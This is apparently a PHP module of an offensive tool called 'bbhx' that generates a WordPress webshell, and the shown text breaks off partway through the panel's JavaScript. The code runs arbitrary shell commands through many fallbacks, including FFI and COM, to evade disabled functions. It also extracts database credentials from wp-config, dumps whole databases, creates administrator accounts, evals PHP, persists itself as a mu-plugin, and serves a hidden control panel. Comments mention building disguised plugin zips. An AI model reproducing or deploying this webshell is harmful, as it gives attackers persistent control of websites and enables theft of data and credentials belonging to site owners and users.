<?php
/**
 * bbhx — shell
 * payload webshell (bbhx shell v3: exec + bypass + file manager + DB + PHP eval + WP actions + panel ber-key) +
 * builder zip (plugin/revslider) + editor snippet
 *
 * Pecahan dari bbhx.php (monolith). Di-require oleh bbhx.php.
 */

/** Kunci panel shell v3 (sekali per proses; disimpan di state shell['key']). */
function shell_key($reset = false) {
    static $key = null;
    if ($reset) $key = null;
    if ($key === null) $key = 'k' . bin2hex(random_bytes(8));
    return $key;
}

/** Tempel metadata shell v3 (kunci panel + versi) ke array shell sebelum disimpan ke state. */
function shell_stamp(array $shell, $key = null) {
    if ($key === null) $key = shell_key();
    return array_merge($shell, ['key' => (string) $key, 'sv' => 3]);
}

// ------------------------------------------------------------------ shell payload
function shell_code($key = null) {
    if ($key === null) $key = shell_key();
    $code = <<<'PHP'
<?php
/**
 * bbhx webshell v3 — pakai: ?bbhx=<command> | ?bbhx=panel&k=<key> | ?bbhx=info | dst
 * Kunci panel: BBHX_KEY (di-generate bbhx, param k). Kosong = tanpa kunci.
 * Aksi bawaan (GET/POST; param bisa lewat query atau body form):
 *   panel&k=<key>                          panel HTML ber-key (terminal, files, database, PHP, info, WP actions)
 *   info                                   JSON info server + wp-config (DB_NAME/USER/PASS/HOST, prefix, wp_version, exec_engine)
 *   ls&d=<dir> | find&d=<dir>&q=<pola> | read&f=<file>[&b64=1] | download&f=<file>
 *   write&f=<file>&d=<base64> | upload&d=<dir>[&name=<nama>] | rm&f=<path>[&r=1] | mkdir&d=<dir> | rename&f=<src>&t=<dst> | chmod&f=<file>&m=0644
 *   sql&q=<query>                          query DB via wp-config.php (mysqli)
 *   dump[&t=tabel1,tabel2][&file=1]        dump SQL database (semua tabel / subset)
 *   wpadmin&u=<login>&p=<pass>[&e=<email>][&role=administrator]   bikin user WP via wp_insert_user
 *   wpplugins                              JSON daftar plugin WP + status aktif
 *   wpcli&c=<args>                         jalankan WP-CLI (wp di PATH / wp-cli.phar di docroot)
 *   cmd&c=<command>[&cwd=<dir>]            exec (dipakai panel)
 *   php&c=<base64>                         eval PHP (output ditangkap)
 *   persist[&f=<path>]                     copy shell ini ke path (default mu-plugin)
 *   selfdestruct&confirm=1                 hapus file ini
 * Selain nama aksi di atas = command shell biasa (GET/POST, opsional &cwd=).
 */
if (isset($_GET['bbhx']) || isset($_POST['bbhx'])) {
    while (ob_get_level() > 0) { @ob_end_clean(); }
    @error_reporting(0);
    @ini_set('display_errors', '0');
    if (!defined('BBHX_SELF')) define('BBHX_SELF', __FILE__);
    if (!defined('BBHX_KEY')) define('BBHX_KEY', '__BBHX_KEY__');

    function bbhx_s_p($k, $d = '') {
        if (isset($_POST[$k]) && !is_array($_POST[$k])) return (string) $_POST[$k];
        if (isset($_GET[$k]) && !is_array($_GET[$k])) return (string) $_GET[$k];
        return $d;
    }
    function bbhx_s_json($d, $code = 200) {
        if (!headers_sent()) { @http_response_code($code); @header('Content-Type: application/json; charset=utf-8'); }
        echo json_encode($d, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
        exit;
    }
    function bbhx_s_disabled() {
        $raw = (string) ini_get('disable_functions');
        if ($raw === '') return [];
        return array_values(array_filter(array_map('trim', explode(',', $raw))));
    }
    function bbhx_s_engine() {
        $dis = bbhx_s_disabled();
        foreach (['shell_exec', 'exec', 'system', 'passthru', 'popen', 'proc_open'] as $f) {
            if (function_exists($f) && !in_array($f, $dis, true)) return $f;
        }
        if (class_exists('FFI')) {
            $fe = strtolower((string) ini_get('ffi.enable'));
            if ($fe !== 'false' && $fe !== '0' && $fe !== 'off') return 'ffi';
        }
        if (class_exists('COM') && stripos(PHP_OS, 'WIN') === 0) return 'com';
        return '';
    }
    /** Baca semua output dari pipe via FFI (popen/fgets/pclose) — fallback kalau fungsi exec di-disable. */
    function bbhx_s_exec_ffi($full) {
        try {
            if (!class_exists('FFI')) return null;
            $fe = strtolower((string) ini_get('ffi.enable'));
            if ($fe === 'false' || $fe === '0' || $fe === 'off') return null;
            if (stripos(PHP_OS, 'WIN') === 0) {
                $ffi = FFI::cdef("void *_popen(const char *command, const char *type); int _pclose(void *stream); char *fgets(char *s, int size, void *stream);", 'msvcrt.dll');
                $fp = $ffi->_popen($full, 'r');
                $closer = '_pclose';
            } else {
                $ffi = FFI::cdef("void *popen(const char *command, const char *type); int pclose(void *stream); char *fgets(char *s, int size, void *stream);", 'libc.so.6');
                $fp = $ffi->popen($full, 'r');
                $closer = 'pclose';
            }
            if (!$fp) return null;
            $buf = FFI::new('char[65536]');
            $out = '';
            while ($ffi->fgets($buf, 65536, $fp)) { $out .= FFI::string($buf); }
            $ffi->$closer($fp);
            return $out;
        } catch (Throwable $e) {
            return null;
        }
    }
    /** Baca output via COM WScript.Shell (Windows, com_dotnet aktif) — fallback terakhir. */
    function bbhx_s_exec_com($full) {
        if (!class_exists('COM') || stripos(PHP_OS, 'WIN') !== 0) return null;
        try {
            $sh = new COM('WScript.Shell');
            $ex = $sh->Exec('cmd.exe /c "' . str_replace('"', '\\"', $full) . '"');
            $out = (string) $ex->StdOut->ReadAll();
            $err = '';
            try { $err = (string) $ex->StdErr->ReadAll(); } catch (Throwable $e2) {}
            if ($err !== '' && stripos($out, $err) === false) $out .= ($out === '' ? '' : "\n") . $err;
            return $out;
        } catch (Throwable $e) {
            return null;
        }
    }
    function bbhx_s_exec($cmd, $cwd = null) {
        $cmd = (string) $cmd;
        if (trim($cmd) === '') return '';
        $full = $cmd . ' 2>&1';
        if ($cwd !== null && $cwd !== '') {
            $full = (stripos(PHP_OS, 'WIN') === 0 ? 'cd /d ' : 'cd ') . escapeshellarg($cwd) . ' && ' . $full;
        }
        $dis = bbhx_s_disabled();
        $can = function ($f) use ($dis) { return function_exists($f) && !in_array($f, $dis, true); };
        $out = null;
        if ($can('shell_exec')) { $r = @shell_exec($full); if ($r !== null) $out = (string) $r; }
        if ($out === null && $can('exec')) { $o = []; @exec($full, $o); if (is_array($o)) $out = implode("\n", $o); }
        if ($out === null && $can('system')) { ob_start(); @system($full); $out = (string) ob_get_clean(); }
        if ($out === null && $can('passthru')) { ob_start(); @passthru($full); $out = (string) ob_get_clean(); }
        if ($out === null && $can('popen')) {
            $fh = @popen($full, 'r');
            if ($fh) { $out = ''; while (!feof($fh)) { $out .= (string) fread($fh, 8192); } @pclose($fh); }
        }
        if ($out === null && $can('proc_open')) {
            $desc = [0 => ['pipe', 'r'], 1 => ['pipe', 'w'], 2 => ['pipe', 'w']];
            $p = @proc_open($full, $desc, $pipes);
            if (is_resource($p)) {
                @fclose($pipes[0]);
                @stream_set_blocking($pipes[1], false);
                @stream_set_blocking($pipes[2], false);
                $out = '';
                $open = [1 => $pipes[1], 2 => $pipes[2]];
                $t0 = microtime(true);
                while ($open && (microtime(true) - $t0) < 90) {
                    $r = array_values($open); $w = null; $e = null;
                    $n = @stream_select($r, $w, $e, 0, 200000);
                    if ($n === false) break;
                    foreach ($r as $s) {
                        $chunk = @fread($s, 65536);
                        if ($chunk !== false && $chunk !== '') $out .= $chunk;
                        if (@feof($s)) { foreach ($open as $k => $v) { if ($v === $s) unset($open[$k]); } }
                    }
                }
                foreach ([1, 2] as $k) { if (isset($pipes[$k]) && is_resource($pipes[$k])) @fclose($pipes[$k]); }
                @proc_close($p);
            }
        }
        if ($out === null) { $out = bbhx_s_exec_ffi($full); }
        if ($out === null) { $out = bbhx_s_exec_com($full); }
        if ($out === null || $out === false) {
            return '[bbhx] semua exec function disabled' . ($dis ? ' (disable_functions=' . implode(',', $dis) . ')' : '');
        }
        return (string) $out;
    }
    /** Cari binary di PATH (where / command -v) buat wp-cli. */
    function bbhx_s_which($bin) {
        $o = trim(bbhx_s_exec((stripos(PHP_OS, 'WIN') === 0 ? 'where ' : 'command -v ') . $bin));
        if ($o === '' || stripos($o, 'tidak') !== false) return '';
        $lines = preg_split('/\r\n|\r|\n/', $o);
        $first = trim((string) ($lines[0] ?? ''));
        if ($first === '' || stripos($first, 'INFO:') === 0 || stripos($first, 'not found') !== false || strpos($first, '[bbhx]') === 0) return '';
        return $first;
    }
    /** Load WordPress (wp-load.php) biar fungsi wp_insert_user/get_plugins tersedia. */
    function bbhx_s_wp_load() {
        if (function_exists('wp_insert_user')) return true;
        $cands = [];
        $dr = rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\');
        if ($dr !== '') $cands[] = $dr . '/wp-load.php';
        $d = __DIR__;
        for ($i = 0; $i < 8 && $d; $i++) { $cands[] = $d . '/wp-load.php'; $nd = dirname($d); if ($nd === $d) break; $d = $nd; }
        $cfg = bbhx_s_wpconfig_path();
        if ($cfg !== '') $cands[] = dirname($cfg) . '/wp-load.php';
        $seen = [];
        foreach ($cands as $p) {
            if (isset($seen[$p]) || !@is_file($p)) continue;
            $seen[$p] = 1;
            if (!defined('WP_USE_THEMES')) define('WP_USE_THEMES', false);
            @ob_start();
            try { @include_once $p; } catch (Throwable $e) {}
            @ob_end_clean();
            if (function_exists('wp_insert_user')) return true;
        }
        return function_exists('wp_insert_user');
    }
    function bbhx_s_wpadmin($u, $p, $e, $role) {
        if (!bbhx_s_wp_load()) return ['ok' => false, 'error' => 'wp-load.php tidak ketemu / gagal load WordPress'];
        if (function_exists('username_exists') && username_exists($u)) return ['ok' => false, 'error' => 'user sudah ada: ' . $u];
        if ($e === '') {
            $host = (string) ($_SERVER['HTTP_HOST'] ?? 'localhost');
            $host = preg_replace('/:\d+$/', '', $host);
            $host = preg_replace('/[^a-zA-Z0-9.\-]/', '', $host);
            $e = $u . '@' . ($host !== '' ? $host : 'localhost') . '.local';
        }
        if (function_exists('email_exists') && email_exists($e)) return ['ok' => false, 'error' => 'email sudah dipakai: ' . $e];
        $r = wp_insert_user(['user_login' => $u, 'user_pass' => $p, 'user_email' => $e, 'role' => $role !== '' ? $role : 'administrator', 'display_name' => $u]);
        if (is_wp_error($r)) return ['ok' => false, 'error' => $r->get_error_message()];
        $user = get_user_by('id', $r);
        $roles = ($user && isset($user->roles)) ? (array) $user->roles : [$role];
        return ['ok' => true, 'id' => (int) $r, 'user_login' => $u, 'user_email' => $e, 'roles' => array_values($roles)];
    }
    function bbhx_s_wpplugins() {
        if (!bbhx_s_wp_load()) return ['ok' => false, 'error' => 'wp-load.php tidak ketemu / gagal load WordPress'];
        if (!function_exists('get_plugins')) { @include_once rtrim(ABSPATH, '/\\') . '/wp-admin/includes/plugin.php'; }
        if (!function_exists('get_plugins')) return ['ok' => false, 'error' => 'get_plugins() tidak tersedia'];
        $all = get_plugins();
        $active = (array) get_option('active_plugins', []);
        $items = [];
        foreach ((array) $all as $file => $d) {
            $items[] = ['file' => (string) $file, 'name' => (string) ($d['Name'] ?? ''), 'version' => (string) ($d['Version'] ?? ''), 'active' => in_array($file, $active, true)];
        }
        return ['ok' => true, 'count' => count($items), 'items' => $items];
    }
    function bbhx_s_wpcli($args) {
        $args = trim((string) $args);
        if ($args === '') return ['ok' => false, 'error' => 'c kosong'];
        $bin = bbhx_s_which('wp');
        $phar = '';
        if ($bin === '') {
            $cands = [];
            $dr = rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\');
            if ($dr !== '') $cands[] = $dr . '/wp-cli.phar';
            $d = __DIR__;
            for ($i = 0; $i < 5 && $d; $i++) { $cands[] = $d . '/wp-cli.phar'; $nd = dirname($d); if ($nd === $d) break; $d = $nd; }
            $cands[] = rtrim(sys_get_temp_dir(), '/\\') . '/wp-cli.phar';
            foreach ($cands as $f) { if (@is_file($f)) { $phar = $f; break; } }
        }
        if ($bin === '' && $phar === '') return ['ok' => false, 'error' => 'wp-cli tidak ketemu (wp di PATH atau wp-cli.phar di docroot/temp)'];
        $cfg = bbhx_s_wpconfig_path();
        $path = defined('ABSPATH') ? rtrim(ABSPATH, '/\\') : ($cfg !== '' ? dirname($cfg) : rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\'));
        $php = bbhx_s_which('php');
        if ($php === '') $php = 'php';
        $cmd = ($bin !== '' ? escapeshellarg($bin) : escapeshellarg($php) . ' ' . escapeshellarg($phar))
            . ' --path=' . escapeshellarg($path) . ' ' . $args . ' 2>&1';
        $out = bbhx_s_exec($cmd);
        return ['ok' => true, 'cmd' => $cmd, 'output' => $out];
    }
    function bbhx_s_dump($only, $file) {
        list($m, $err) = bbhx_s_db();
        if (!$m) return ['ok' => false, 'error' => $err];
        $db = '';
        $r0 = $m->query('SELECT DATABASE()');
        if ($r0 && ($row0 = $r0->fetch_row())) $db = (string) $row0[0];
        $tables = [];
        $res = $m->query('SHOW TABLES');
        if ($res) { while ($row = $res->fetch_row()) $tables[] = (string) $row[0]; $res->free(); }
        if ($only) $tables = array_values(array_intersect($tables, $only));
        while (ob_get_level() > 0) { @ob_end_clean(); }
        if (!headers_sent()) {
            @header('Content-Type: ' . ($file ? 'application/sql' : 'text/plain') . '; charset=utf-8');
            if ($file) @header('Content-Disposition: attachment; filename="' . preg_replace('/[^a-zA-Z0-9_.\-]/', '_', $db !== '' ? $db : 'dump') . '.sql"');
        }
        echo "-- bbhx dump " . date('c') . " db=" . $db . "\nSET NAMES utf8mb4;\nSET FOREIGN_KEY_CHECKS=0;\n";
        foreach ($tables as $t) {
            $cr = $m->query('SHOW CREATE TABLE `' . str_replace('`', '``', $t) . '`');
            if (!$cr) continue;
            $row = $cr->fetch_row();
            $cr->free();
            echo "\n-- Tabel " . $t . "\nDROP TABLE IF EXISTS `" . $t . "`;\n" . ($row[1] ?? '') . ";\n";
            $rr = $m->query('SELECT * FROM `' . str_replace('`', '``', $t) . '`', MYSQLI_USE_RESULT);
            if (!$rr) continue;
            $n = 0;
            while ($row = $rr->fetch_row()) {
                $vals = [];
                foreach ($row as $v) $vals[] = $v === null ? 'NULL' : "'" . $m->real_escape_string((string) $v) . "'";
                echo 'INSERT INTO `' . $t . '` VALUES (' . implode(',', $vals) . ");\n";
                if ((++$n % 500) === 0) { @flush(); }
            }
            $rr->free();
        }
        echo "\nSET FOREIGN_KEY_CHECKS=1;\n";
        exit;
    }
    function bbhx_s_wpconfig_path() {
        $c = [];
        if (defined('ABSPATH')) $c[] = rtrim(ABSPATH, '/\\') . '/wp-config.php';
        $dr = rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\');
        if ($dr !== '') $c[] = $dr . '/wp-config.php';
        $d = __DIR__;
        for ($i = 0; $i < 7 && $d; $i++) { $c[] = $d . '/wp-config.php'; $nd = dirname($d); if ($nd === $d) break; $d = $nd; }
        if (function_exists('getcwd')) {
            $d = getcwd();
            for ($i = 0; $i < 7 && $d; $i++) { $c[] = $d . '/wp-config.php'; $nd = dirname($d); if ($nd === $d) break; $d = $nd; }
        }
        foreach ($c as $p) { if (@is_file($p)) return $p; }
        return '';
    }
    function bbhx_s_info() {
        $u = @get_current_user();
        if (function_exists('posix_geteuid') && function_exists('posix_getpwuid')) {
            $pw = @posix_getpwuid(@posix_geteuid());
            if (is_array($pw) && !empty($pw['name'])) $u = $pw['name'];
        }
        $i = [
            'php' => PHP_VERSION, 'sapi' => PHP_SAPI, 'os' => PHP_OS, 'uname' => @php_uname(),
            'user' => $u, 'pid' => @getmypid(), 'cwd' => @getcwd(),
            'uid_gid' => function_exists('posix_geteuid') ? (@posix_geteuid() . ':' . @posix_getegid()) : '',
            'doc_root' => (string) ($_SERVER['DOCUMENT_ROOT'] ?? ''),
            'server' => (string) ($_SERVER['SERVER_SOFTWARE'] ?? ''),
            'server_addr' => (string) ($_SERVER['SERVER_ADDR'] ?? ''),
            'server_name' => (string) ($_SERVER['SERVER_NAME'] ?? ''),
            'https' => (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 1 : 0,
            'self' => BBHX_SELF, 'self_url' => bbhx_s_url(BBHX_SELF),
            'shell_version' => 3, 'key_required' => (BBHX_KEY !== '') ? 1 : 0,
            'exec_engine' => bbhx_s_engine(),
            'disable_functions' => implode(',', bbhx_s_disabled()),
            'open_basedir' => (string) ini_get('open_basedir'),
            'memory_limit' => (string) ini_get('memory_limit'),
            'max_execution_time' => (string) ini_get('max_execution_time'),
            'upload_max_filesize' => (string) ini_get('upload_max_filesize'),
            'post_max_size' => (string) ini_get('post_max_size'),
            'free_space' => @disk_free_space(__DIR__),
            'total_space' => @disk_total_space(__DIR__),
            'ext' => [
                'mysqli' => class_exists('mysqli'),
                'pdo_mysql' => extension_loaded('pdo_mysql'),
                'curl' => function_exists('curl_init'),
                'openssl' => extension_loaded('openssl'),
                'gd' => function_exists('imagecreatetruecolor'),
                'zip' => class_exists('ZipArchive'),
                'posix' => function_exists('posix_geteuid'),
                'proc_open' => function_exists('proc_open'),
                'ffi' => class_exists('FFI'),
                'com' => class_exists('COM'),
                'wp_cli_phar' => (function_exists('bbhx_s_which') && bbhx_s_which('wp') !== '') || @is_file(rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\') . '/wp-cli.phar'),
            ],
        ];
        $w = ['wp_config' => '', 'db_name' => '', 'db_user' => '', 'db_pass' => '', 'db_host' => '', 'table_prefix' => '', 'wp_version' => ''];
        $cfg = bbhx_s_wpconfig_path();
        if ($cfg !== '') {
            $w['wp_config'] = $cfg;
            $src = (string) @file_get_contents($cfg);
            foreach (['DB_NAME', 'DB_USER', 'DB_PASSWORD', 'DB_HOST'] as $k) {
                if (preg_match('/define\s*\(\s*[\'"]' . $k . '[\'"]\s*,\s*[\'"]([^\'"]*)[\'"]\s*\)/i', $src, $m)) $w[strtolower($k)] = $m[1];
            }
            if (preg_match('/\$table_prefix\s*=\s*[\'"]([^\'"]+)[\'"]/', $src, $m)) $w['table_prefix'] = $m[1];
        }
        $vp = '';
        if (defined('ABSPATH')) $vp = rtrim(ABSPATH, '/\\') . '/wp-includes/version.php';
        if ($vp === '' || !@is_file($vp)) { if ($cfg !== '') $vp = dirname($cfg) . '/wp-includes/version.php'; }
        if ($vp !== '' && @is_file($vp)) {
            $v = (string) @file_get_contents($vp);
            if (preg_match('/\$wp_version\s*=\s*[\'"]([^\'"]+)[\'"]/', $v, $m)) $w['wp_version'] = $m[1];
        }
        return array_merge($i, $w);
    }
    function bbhx_s_url($path) {
        $dr = rtrim(str_replace('\\', '/', (string) ($_SERVER['DOCUMENT_ROOT'] ?? '')), '/');
        $p = str_replace('\\', '/', (string) $path);
        if ($dr !== '' && stripos($p, $dr) === 0) $p = substr($p, strlen($dr));
        return $p;
    }
    function bbhx_s_abs($p) {
        $p = (string) $p;
        if ($p === '') return (string) getcwd();
        if (preg_match('#^([A-Za-z]:[\\\\/]|/)#', $p)) return $p;
        return rtrim((string) getcwd(), '/\\') . DIRECTORY_SEPARATOR . $p;
    }
    function bbhx_s_db() {
        $w = bbhx_s_info();
        if ($w['db_name'] === '') return [null, 'wp-config/DB_NAME tidak ketemu'];
        if (!class_exists('mysqli')) return [null, 'mysqli tidak tersedia'];
        $host = $w['db_host']; $port = null;
        if (strpos($host, ':') !== false && strpos($host, '/') === false) { list($host, $port) = explode(':', $host, 2); }
        try {
            $m = @new mysqli($host, $w['db_user'], $w['db_pass'], $w['db_name'], $port !== null ? (int) $port : null);
        } catch (Throwable $e) {
            return [null, 'mysqli: ' . $e->getMessage()];
        }
        if (!$m || $m->connect_errno) return [null, 'mysqli connect gagal: ' . ($m ? $m->connect_error : 'n/a')];
        @$m->set_charset('utf8mb4');
        return [$m, null];
    }
    function bbhx_s_sql($q) {
        $q = trim((string) $q);
        if ($q === '') return ['ok' => false, 'error' => 'query kosong'];
        list($m, $err) = bbhx_s_db();
        if (!$m) return ['ok' => false, 'error' => $err];
        try {
            $res = $m->query($q);
            if ($res === false) return ['ok' => false, 'error' => $m->error];
            if ($res === true) return ['ok' => true, 'type' => 'exec', 'affected' => $m->affected_rows, 'insert_id' => $m->insert_id];
            $cols = [];
            foreach ($res->fetch_fields() as $f) $cols[] = $f->name;
            $rows = []; $n = 0;
            while ($row = $res->fetch_row()) { $rows[] = $row; if (++$n >= 2000) break; }
            $res->free();
            return ['ok' => true, 'type' => 'rows', 'columns' => $cols, 'rows' => $rows, 'count' => count($rows), 'truncated' => $n >= 2000];
        } catch (Throwable $e) {
            return ['ok' => false, 'error' => $e->getMessage()];
        }
    }
    function bbhx_s_ls($dir) {
        $dir = bbhx_s_abs($dir);
        if (!@is_dir($dir)) return ['ok' => false, 'error' => 'bukan folder: ' . $dir];
        $dh = @opendir($dir);
        if (!$dh) return ['ok' => false, 'error' => 'tidak bisa buka folder: ' . $dir];
        $items = [];
        while (($e = @readdir($dh)) !== false) {
            if ($e === '.' || $e === '..') continue;
            $p = rtrim($dir, '/\\') . DIRECTORY_SEPARATOR . $e;
            $st = @stat($p);
            $isDir = @is_dir($p);
            $items[] = [
                'name' => $e, 'path' => $p, 'type' => $isDir ? 'dir' : (@is_link($p) ? 'link' : 'file'),
                'size' => $st ? $st['size'] : 0, 'mtime' => $st ? $st['mtime'] : 0,
                'perm' => $st ? substr(sprintf('%o', $st['mode']), -4) : '', 'writable' => @is_writable($p),
            ];
        }
        @closedir($dh);
        usort($items, function ($a, $b) {
            if ($a['type'] === 'dir' && $b['type'] !== 'dir') return -1;
            if ($a['type'] !== 'dir' && $b['type'] === 'dir') return 1;
            return strcasecmp($a['name'], $b['name']);
        });
        $parent = dirname($dir);
        if ($parent === $dir) $parent = '';
        return ['ok' => true, 'dir' => $dir, 'parent' => $parent, 'items' => $items];
    }
    function bbhx_s_find($dir, $q, $max = 200) {
        $dir = bbhx_s_abs($dir);
        if (!@is_dir($dir)) return ['ok' => false, 'error' => 'bukan folder: ' . $dir];
        $q = (string) $q;
        if ($q === '') return ['ok' => false, 'error' => 'q kosong'];
        $hasWild = (strpos($q, '*') !== false || strpos($q, '?') !== false);
        $rx = '/^' . str_replace(['\*', '\?'], ['.*', '.'], preg_quote($q, '/')) . '$/i';
        $res = [];
        $walk = function ($d, $depth) use (&$walk, &$res, $q, $max, $hasWild, $rx) {
            if ($depth > 8 || count($res) >= $max) return;
            $items = @scandir($d);
            if (!is_array($items)) return;
            foreach ($items as $e) {
                if ($e === '.' || $e === '..') continue;
                $p = rtrim($d, '/\\') . DIRECTORY_SEPARATOR . $e;
                $match = $hasWild ? (bool) preg_match($rx, $e) : (stripos($e, $q) !== false);
                if ($match) {
                    $st = @stat($p);
                    $res[] = ['name' => $e, 'path' => $p, 'type' => @is_dir($p) ? 'dir' : 'file', 'size' => $st ? $st['size'] : 0, 'mtime' => $st ? $st['mtime'] : 0];
                    if (count($res) >= $max) return;
                }
                if (@is_dir($p) && !@is_link($p)) $walk($p, $depth + 1);
            }
        };
        $walk($dir, 0);
        return ['ok' => true, 'dir' => $dir, 'q' => $q, 'items' => $res, 'truncated' => count($res) >= $max];
    }
    function bbhx_s_rrm($p) {
        if (@is_link($p) || @is_file($p)) return @unlink($p);
        if (@is_dir($p)) {
            $items = @scandir($p);
            if (is_array($items)) foreach ($items as $e) { if ($e === '.' || $e === '..') continue; bbhx_s_rrm(rtrim($p, '/\\') . DIRECTORY_SEPARATOR . $e); }
            return @rmdir($p);
        }
        return false;
    }

    $raw = isset($_GET['bbhx']) && !is_array($_GET['bbhx']) ? (string) $_GET['bbhx'] : '';
    if ($raw === '' && isset($_POST['bbhx']) && !is_array($_POST['bbhx'])) $raw = (string) $_POST['bbhx'];
    $act = strtolower(trim($raw));

    if ($act === 'panel') {
        if (BBHX_KEY !== '' && !hash_equals((string) BBHX_KEY, bbhx_s_p('k'))) {
            if (!headers_sent()) { @http_response_code(403); @header('Content-Type: text/plain; charset=utf-8'); }
            echo '403 Forbidden';
            exit;
        }
        if (!headers_sent()) @header('Content-Type: text/html; charset=utf-8');
        echo <<<'HTML'
<!DOCTYPE html>
<html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>bbhx panel</title>
<style>
:root{--bg:#0e1116;--p:#161b22;--b:#2d333b;--t:#e6edf3;--d:#8b949e;--a:#58a6ff;--r:#f85149;--g:#3fb950}
*{box-sizing:border-box}
body{margin:0;background:var(--bg);color:var(--t);font:13px/1.45 ui-monospace,Consolas,Menlo,monospace}
header{display:flex;gap:10px;align-items:center;padding:8px 12px;background:#010409;border-bottom:1px solid var(--b);flex-wrap:wrap}
header b{color:var(--a)}
header span{color:var(--d)}
nav{display:flex;gap:4px;padding:6px 10px;background:var(--p);border-bottom:1px solid var(--b);flex-wrap:wrap}
nav button{background:transparent;border:1px solid transparent;color:var(--d);padding:5px 10px;border-radius:6px;cursor:pointer}
nav button.on{color:var(--t);border-color:var(--b);background:var(--bg)}
main{padding:10px}
section{display:none}
section.on{display:block}
input,textarea,button{font:inherit;color:var(--t);background:var(--bg);border:1px solid var(--b);border-radius:6px;padding:5px 8px}
button{cursor:pointer}
button:hover{border-color:var(--a)}
button.p{background:#1f6feb;border-color:#1f6feb}
pre{background:#010409;border:1px solid var(--b);border-radius:6px;padding:8px;overflow:auto;max-height:58vh;margin:6px 0;white-space:pre-wrap;word-break:break-word}
.row{display:flex;gap:6px;align-items:center;flex-wrap:wrap;margin:6px 0}
.grow{flex:1;min-width:120px}
table{border-collapse:collapse;width:100%}
th,td{border-bottom:1px solid var(--b);padding:4px 6px;text-align:left;vertical-align:top}
th{color:var(--d);font-weight:600;position:sticky;top:0;background:var(--p)}
.fs{max-height:50vh;overflow:auto;border:1px solid var(--b);border-radius:6px}
.dir{color:var(--a);cursor:pointer}
.f{cursor:pointer}
.sz{color:var(--d);white-space:nowrap}
a{color:var(--a)}
.err{color:var(--r)}
.ok{color:var(--g)}
.muted{color:var(--d)}
textarea{width:100%;min-height:38vh;resize:vertical}
</style></head><body>
<header><b>bbhx panel</b><span id="hdrinfo">loading...</span></header>
<nav><button data-t="term" class="on">Terminal</button><button data-t="files">Files</button><button data-t="db">Database</button><button data-t="php">PHP</button><button data-t="info">Info</button></nav>
<main>
<section id="term" class="on">
<div class="row"><span class="muted">cwd</span><input id="tcwd" class="grow" placeholder="(default)"><button id="tclear">Clear</button></div>
<pre id="tout">ketik command lalu Enter...</pre>
<div class="row"><span class="ok">$</span><input id="tcmd" class="grow" autocomplete="off" placeholder="whoami"><button class="p" id="trun">Run</button></div>
</section>
<section id="files">
<div class="row"><button id="fup">Up</button><input id="fpath" class="grow" placeholder="/path/ke/folder"><button id="fgo">Go</button><button id="fmkdir">New folder</button><button id="fnew">New file</button><button id="fupbtn">Upload</button><input type="file" id="ffile" style="display:none"><button id="fref">Refresh</button></div>
<div class="fs"><table><thead><tr><th>Name</th><th>Size</th><th>Modified</th><th>Perm</th><th></th></tr></thead><tbody id="ftbody"></tbody></table></div>
<div class="row muted" id="fstat"></div>
<div id="editor" style="display:none">
<div class="row"><b id="ename"></b><span class="grow"></span><button class="p" id="esave">Save</button><button id="eclose">Close</button></div>
<textarea id="etext" spellcheck="false"></textarea>
</div>
</section>
<section id="db">
<div class="row muted" id="dbinfo"></div>
<div class="row"><input id="dbsql" class="grow" placeholder="SELECT * FROM wp_users LIMIT 5"><button class="p" id="dbrun">Run</button></div>
<pre id="dbout">-</pre>
<div class="fs" id="dbtable" style="display:none"><table><thead id="dbhead"></thead><tbody id="dbbody"></tbody></table></div>
</section>
<section id="php">
<div class="row muted">PHP eval (output ditangkap)</div>
<textarea id="pcode" spellcheck="false">echo PHP_VERSION;</textarea>
<div class="row"><button class="p" id="prun">Run</button></div>
<pre id="pout">-</pre>
</section>
<section id="info">
<div class="row"><button id="iref">Refresh</button><button id="ipersist">Persist ke mu-plugin</button><button id="iself" class="err">Self-destruct</button></div>
<pre id="iout">-</pre>
</section>
</main>
<script>
(function(){
var B=location.pathname;
var K='__BBHX_KEY__';
function U(q){return B+'?bbhx='+q+(K?'&k='+encodeURIComponent(K):'')}
function $(i){return document.getElementById(i)}
function qs(o){var a=[];for(var k in o){if(Object.prototype.hasOwnProperty.call(o,k))a.push(encodeURIComponent(k)+'='+encodeURIComponent(o[k]))}return a.join('&')}
function jget(u){return fetch(u).then(function(r){return r.json()})}
function esc(s){return String(s==null?'':s).replace(/[&<>"]/g,function(c){return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[c]})}
function size(n){n=Number(n)||0;if(n<1024)return n+' B';if(n<1048576)return (n/1024).toFixed(1)+' KB';if(n<1073741824)return (n/1048576).toFixed(1)+' MB';return (n/1073741824).toFixed(2)+' GB'}
function dt(t){if(!t)return '';return new Date(t*1000).toLocaleString()}
function tab(t){var bs=document.querySelectorAll('nav button');for(var i=0;i<bs.length;i++){bs[i].className=bs[i].getAttribute('data-t')===t?'on':''}var ss=document.querySelectorAll('main section');for(var j=0;j<ss.length;j++){ss[j].className=ss[j].id===t?'on':''}if(t==='info')loadInfo()}
var nb=document.querySelectorAll('nav button');for(var i=0;i<nb.length;i++){nb[i].onclick=function(){tab(this.getAttribute('data-t'))}}
var hist=[],hp=0;
function term(cmd){if(!cmd)return;hist.push(cmd);hp=hist.length;var out=$('tout');out.textContent+='\n$ '+cmd+'\n';fetch(U('cmd'),{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:qs({c:cmd,cwd:$('tcwd').value})}).then(function(r){return r.text()}).then(function(t){out.textContent+=t+(t.slice(-1)==='\n'?'':'\n');out.scrollTop=out.scrollHeight})}
$('trun').onclick=function(){var c=$('tcmd').value;$('tcmd').value='';term(c)};
$('tcmd').onkeydown=function(e){if(e.key==='Enter'){var c=this.value;this.value='';term(c)}else if(e.key==='ArrowUp'){if(hp>0){hp--;this.value=hist[hp]}e.preventDefault()}else if(e.key==='ArrowDown'){if(hp<hist.length-1){hp++;this.value=hist[hp]}else{hp=hist.length;this.value=''}e.preventDefault()}};
$('tclear').onclick=function(){$('tout').textContent=''};
var cur='';
